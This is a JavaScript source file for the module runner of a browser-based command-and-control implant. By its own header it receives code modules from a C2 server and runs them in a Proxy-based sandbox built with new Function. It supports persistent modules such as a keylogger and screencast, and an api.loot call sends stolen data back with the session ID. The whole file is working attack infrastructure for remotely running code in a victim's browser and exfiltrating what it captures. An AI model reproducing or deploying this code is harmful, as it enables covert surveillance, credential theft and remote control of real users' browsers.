/**
 * runner.js - Module execution engine.
 *
 * Receives module objects from C2, executes them in isolated function scopes,
 * and reports results back. Supports persistent modules (keylogger, screencast)
 * that run continuously.
 */

const ModuleRunner = (() => {
  const _modules = new Map();
  let _comms = null;
  let _sessionId = null;

  function init(comms, sessionId) {
    _comms = comms;
    _sessionId = sessionId;
  }

  /**
   * Receive and execute a module.
   * @param {object} moduleObj - { id, code, args, timeout, persistent }
   */
  async function receive(moduleObj) {
    const { id, tid, code, args = {}, timeout = 30000, persistent = false } = moduleObj;
    const reportId = tid || id;

    if (_modules.has(id)) {
      _reportError(reportId, 'Module already running');
      return;
    }

    const ctx = _createContext(id, reportId, persistent);
    _modules.set(id, ctx);

    try {
      ctx.state = 'executing';

      if (timeout > 0 && !persistent) {
        ctx.timeoutId = setTimeout(() => {
          if (ctx.state === 'executing') {
            _reportError(reportId, 'Module timed out');
            _cleanup(id);
          }
        }, timeout);
      }

      const sandbox = _createSandbox(ctx.api);
      const fn = new Function('args', 'api', 'sandbox',
        'with(sandbox){return (' + code + ')(args, api)}');
      const result = await fn(args, ctx.api, sandbox);

      const isPersistent = persistent || (result && result.persistent === true);

      if (!isPersistent) {
        _reportResult(reportId, result);
        _cleanup(id);
      } else {
        if (ctx.timeoutId) {
          clearTimeout(ctx.timeoutId);
          ctx.timeoutId = null;
        }
        if (result && typeof result.stop === 'function') {
          ctx.stopFn = result.stop;
        }
      }
    } catch (e) {
      _reportError(reportId, e.message || String(e));
      _cleanup(id);
    }
  }

  function _createContext(id, reportId, persistent) {
    const ctx = {
      state: 'loaded',
      aborted: false,
      timeoutId: null,
      stopFn: null,
      cleanupFns: [],
    };

    const api = function(data) {
      if (!ctx.aborted) _reportResult(reportId, data);
    };

    api.report = function(data) {
      if (!ctx.aborted) _reportResult(reportId, data);
    };

    api.loot = function(data) {
      if (ctx.aborted) return;
      if (_comms) {
        _comms.send({
          type: 'loot',
          sid: _sessionId,
          data: { moduleId: reportId, loot: data }
        });
      }
    };

    api.onCleanup = function(fn) {
      if (!ctx.aborted) ctx.cleanupFns.push(fn);
    };

    api.stop = function() {
      _cleanup(id);
    };

    api.query = function(selector) { return document.querySelector(selector); };
    api.queryAll = function(selector) { return Array.from(document.querySelectorAll(selector)); };
    api.createElement = function(tag) { return document.createElement(tag); };

    api.listen = function(target, event, handler, opts) {
      target.addEventListener(event, handler, opts);
      ctx.cleanupFns.push(() => target.removeEventListener(event, handler, opts));
    };

    api.setInterval = function(fn, ms) {
      const tid = setInterval(fn, ms);
      ctx.cleanupFns.push(() => clearInterval(tid));
      return tid;
    };

    api.setTimeout = function(fn, ms) {
      const tid = setTimeout(fn, ms);
      ctx.cleanupFns.push(() => clearTimeout(tid));
      return tid;
    };

    ctx.api = Object.freeze(api);
    return ctx;
  }

  const _ALLOWED_GLOBALS = [
    'window', 'self', 'globalThis',
    'console', 'setTimeout', 'setInterval', 'clearTimeout', 'clearInterval',
    'fetch', 'Request', 'Response', 'Headers', 'URL', 'URLSearchParams',
    'TextEncoder', 'TextDecoder', 'crypto', 'btoa', 'atob',
    'JSON', 'Math', 'Date', 'Array', 'Object', 'String', 'Number', 'Boolean',
    'Map', 'Set', 'Promise', 'Symbol', 'RegExp', 'Error', 'TypeError',
    'Blob', 'File', 'FileReader', 'FormData',
    'document', 'navigator', 'location', 'performance', 'screen', 'history',
    'localStorage', 'sessionStorage', 'indexedDB',
    'opener', 'parent', 'top', 'frames',
    'XMLHttpRequest', 'WebSocket', 'EventSource',
    'parseInt', 'parseFloat', 'isNaN', 'isFinite', 'encodeURIComponent',
    'decodeURIComponent', 'encodeURI', 'decodeURI',
    'Uint8Array', 'Int8Array', 'Uint16Array', 'ArrayBuffer', 'DataView',
    'Image', 'canvas', 'Intl', 'Notification', 'RTCPeerConnection',
    'BroadcastChannel', 'MessageChannel', 'Worker', 'Proxy', 'Reflect',
    'undefined', 'NaN', 'Infinity',
    'OfflineAudioContext', 'AudioContext', 'webkitOfflineAudioContext',
    'caches', 'ServiceWorker', 'matchMedia', 'open',
    'HTMLFormElement', 'HTMLInputElement', 'HTMLSelectElement', 'HTMLTextAreaElement',
    'HTMLAnchorElement', 'HTMLImageElement', 'HTMLDivElement', 'HTMLSpanElement',
    'HTMLButtonElement', 'HTMLTableElement', 'Node', 'Element',
    'Event', 'KeyboardEvent', 'MouseEvent', 'CustomEvent', 'ClipboardEvent',
    'DOMParser', 'NodeList', 'HTMLCollection', 'NodeFilter', 'TreeWalker', 'Range', 'Selection',
    'CSSStyleDeclaration', 'CSSStyleSheet', 'StyleSheet', 'MediaQueryList',
    'alert', 'confirm', 'postMessage', 'queueMicrotask',
    'AbortController', 'AbortSignal',
    'getComputedStyle', 'requestAnimationFrame', 'cancelAnimationFrame',
    'MutationObserver', 'IntersectionObserver', 'ResizeObserver'
  ];

  function _createSandbox(api) {
    if (typeof Proxy === 'undefined') return {};
    var G = typeof window !== 'undefined' ? window : self;
    var allowed = new Set(_ALLOWED_GLOBALS);
    var sandbox = {};
    var _BIND_FNS = {
      'setTimeout':1,'setInterval':1,'clearTimeout':1,'clearInterval':1,
      'fetch':1,'getComputedStyle':1,'requestAnimationFrame':1,'cancelAnimationFrame':1,
      'btoa':1,'atob':1,'parseInt':1,'parseFloat':1,'isNaN':1,'isFinite':1,
      'encodeURIComponent':1,'decodeURIComponent':1,'encodeURI':1,'decodeURI':1,
      'postMessage':1,'queueMicrotask':1,'alert':1,'confirm':1
    };
    for (var i = 0; i < _ALLOWED_GLOBALS.length; i++) {
      var k = _ALLOWED_GLOBALS[i];
      if (k in G) {
        if (_BIND_FNS[k] && typeof G[k] === 'function') {
          try { sandbox[k] = G[k].bind(G); } catch(e) { sandbox[k] = G[k]; }
        } else {
          sandbox[k] = G[k];
        }
      }
    }
    return new Proxy(sandbox, {
      has: function(t, p) { if (p === 'args' || p === 'api' || p === 'sandbox') return false; return true; },
      get: function(target, prop) {
        if (prop === Symbol.unscopables) return undefined;
        if (prop in target) return target[prop];
        return undefined;
      },
      set: function(target, prop, value) {
        if (allowed.has(prop)) return true;
        target[prop] = value;
        return true;
      }
    });
  }

  function _reportResult(tid, data) {
    if (_comms) {
      _comms.send({
        type: 'result',
        tid: tid,
        sid: _sessionId,
        result: data,
        success: true
      });
    }
  }

  function _reportError(tid, error) {
    if (_comms) {
      _comms.send({
        type: 'result',
        tid: tid,
        sid: _sessionId,
        error: error,
        success: false
      });
    }
  }

  function _cleanup(id) {
    const ctx = _modules.get(id);
    if (!ctx) return;

    ctx.state = 'cleaned';
    ctx.aborted = true;

    if (ctx.timeoutId) {
      clearTimeout(ctx.timeoutId);
      ctx.timeoutId = null;
    }

    if (ctx.stopFn) {
      try { ctx.stopFn(); } catch (_) {}
      ctx.stopFn = null;
    }

    for (const fn of ctx.cleanupFns) {
      try { fn(); } catch (_) {}
    }
    ctx.cleanupFns.length = 0;

    _modules.delete(id);
  }

  function stopModule(id) {
    _cleanup(id);
  }

  function stopAll() {
    for (const id of _modules.keys()) {
      _cleanup(id);
    }
  }

  function listActive() {
    return Array.from(_modules.keys());
  }

  return { init, receive, stopModule, stopAll, listActive };
})();

if (typeof module !== 'undefined' && module.exports) {
  module.exports = ModuleRunner;
}
